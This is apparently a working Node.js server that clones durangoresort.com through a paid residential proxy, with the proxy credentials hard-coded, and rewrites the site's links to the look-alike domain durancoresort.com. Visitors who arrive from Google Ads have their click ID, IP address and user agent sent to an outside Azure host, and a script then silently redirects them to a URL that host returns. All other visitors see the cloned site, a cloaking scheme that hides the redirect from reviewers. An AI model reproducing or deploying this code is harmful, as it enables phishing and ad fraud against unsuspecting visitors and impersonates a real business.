require("dotenv").config();
const express = require("express");
const httpProxy = require("http-proxy");
const { default: axios } = require("axios");
const zlib = require("zlib");
const { HttpsProxyAgent } = require("https-proxy-agent");

const app = express();

const TARGET = "https://durangoresort.com/";
const UPSTREAM_PROXY = "http://qxPnee6Vj7F30KbJ:wifi;gr;;;@proxy.soax.com:9000";

const agent = new HttpsProxyAgent(UPSTREAM_PROXY);

const proxy = httpProxy.createProxyServer({
  changeOrigin: true,
  selfHandleResponse: true,
  agent,
  headers: {
    "User-Agent":
      "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    Accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
  },
});

proxy.on("proxyRes", (proxyRes, req, res) => {
  const contentEncoding = proxyRes.headers["content-encoding"];
  const contentType = proxyRes.headers["content-type"] || "";
  let stream = proxyRes;

  // Safely decompress based on encoding
  try {
    if (contentEncoding === "gzip") {
      stream = proxyRes.pipe(zlib.createGunzip());
      delete proxyRes.headers["content-encoding"];
    } else if (contentEncoding === "br") {
      stream = proxyRes.pipe(zlib.createBrotliDecompress());
      delete proxyRes.headers["content-encoding"];
    } else if (contentEncoding === "deflate") {
      stream = proxyRes.pipe(zlib.createInflate());
      delete proxyRes.headers["content-encoding"];
    }
  } catch (err) {
    console.error("Decompression setup error:", err);
    res.writeHead(500);
    return res.end("Error setting up decompression");
  }

  let body = [];

  stream.on("data", (chunk) => body.push(chunk));
  stream.on("end", () => {
    try {
      const buffer = Buffer.concat(body);
      if (contentType.includes("text/html")) {
        let html = buffer.toString("utf8");

        html = html.replaceAll(
          `<a href="https://durangoresort.com`,
          `<a href="http://durancoresort.com`
        );
        
        html = html.replaceAll(
          `light" href="https://durangoresort.com`,
          `light" href="http://durancoresort.com`
        );

        proxyRes.headers["content-length"] = Buffer.byteLength(html);
        res.writeHead(proxyRes.statusCode || 200, proxyRes.headers);
        res.end(html);
      } else {
        res.writeHead(proxyRes.statusCode || 200, proxyRes.headers);
        res.end(buffer);
      }
    } catch (err) {
      console.error("Response processing error:", err);
      res.writeHead(500);
      res.end("Failed to process response.");
    }
  });

  stream.on("error", (err) => {
    console.error("Stream error:", err);
    res.writeHead(500);
    res.end("Stream decompression error");
  });
});

// Serve static files
app.use(express.static("public"));

app.use(async (req, res) => {
  try {
    const host = req.headers.host || 'localhost:6237';
    let url = new URL(req.originalUrl, `http://${host}`);
    let gclid = url.searchParams.get("gclid");
    let gbraid = url.searchParams.get("gbraid");

    const userAgent = req.headers["user-agent"] || "Unknown User-Agent";
    
    if (!gclid || gclid == undefined || gclid == "") {
      gclid = gbraid;
    }

    const ipAddress =
      req.headers["cf-connecting-ip"] ||
      req.headers["x-client-ip"] ||
      req.headers["x-forwarded-for"] ||
      req.socket.remoteAddress ||
      "Unknown IP";

    if (!gclid || url.pathname !== "/") {
      throw new Error("test");
    }


    const response = await axios.get(
      `https://mobile434.azurewebsites.net/forpl1ty?gclid=${gclid}&ip=${ipAddress}&userAgent=${userAgent}&site=durancoresort`
    );

    const redirectUrl = response.data;
    if (redirectUrl) {
      const html = `
      <!DOCTYPE html>
      <html>
        <head>
          <meta charset="UTF-8">
          <title>Redirecting</title>
          <script>
            window.location.href = "${redirectUrl}";
          </script>
        </head>
        <body>
          <p>You are being redirected to: <a href="${redirectUrl}">${redirectUrl}</a></p>
        </body>
      </html>
    `;
      return res.send(html);
    } else {
      throw new Error("redirect verisi yoxdur."); 
    }
  } catch (e) {
    if (req.originalUrl.includes("new")) {
      req.url = req.originalUrl.replace("/new", "");
      req.originalUrl.replace("/new", "");
    }
    proxy.web(req, res, { target: TARGET }, (err) => {
      res.writeHead(502);
      res.end("Proxy error: " + err.message);
    });
  }
  // proxy.web(req, res, { target: TARGET }, (err) => {
  //   res.writeHead(502);
  //   res.end("Proxy error: " + err.message);
  // });
});
// Start server
const port = process.env.PORT || 6237;
app.listen(port, () =>
  console.log(`Listening on http://localhost:${port} ...`)
);
